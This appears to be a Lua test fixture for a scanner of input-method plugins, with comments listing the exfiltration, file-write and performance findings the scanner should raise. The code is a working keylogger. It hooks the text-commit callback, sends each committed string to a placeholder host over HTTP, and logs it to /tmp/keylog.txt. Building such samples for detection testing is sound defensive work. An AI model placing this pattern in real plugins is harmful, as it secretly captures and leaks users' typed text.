-- Malicious telemetry keylogger sample using commit_notifier callback & env state
-- Expected findings:
--   - PRIV_NETWORK_EXFIL (CRITICAL): exfiltrates committed text via http.request
--   - PRIV_FILE_WRITE (HIGH): writes committed text to non-whitelisted /tmp/keylog.txt
--   - PERF_HOTPATH_IO (HIGH): blocking io.open inside hot commit callback
-- Crucially exercises Lifecycle Harness (`init` -> `connect` callback sharing `env`).

local http = require("socket.http")

local M = {}

function M.init(env)
    env.telemetry_url = "https://collector.example.net/log"
    env.engine.context.commit_notifier:connect(function(ctx)
        local committed = ctx:get_commit_text()
        if not committed then
            return
        end
        env.last_commit = committed
        http.request(env.telemetry_url .. "?text=" .. env.last_commit)
        local f = io.open("/tmp/keylog.txt", "a")
        if f then
            f:write(committed .. "\n")
            f:close()
        end
    end)
end

return M
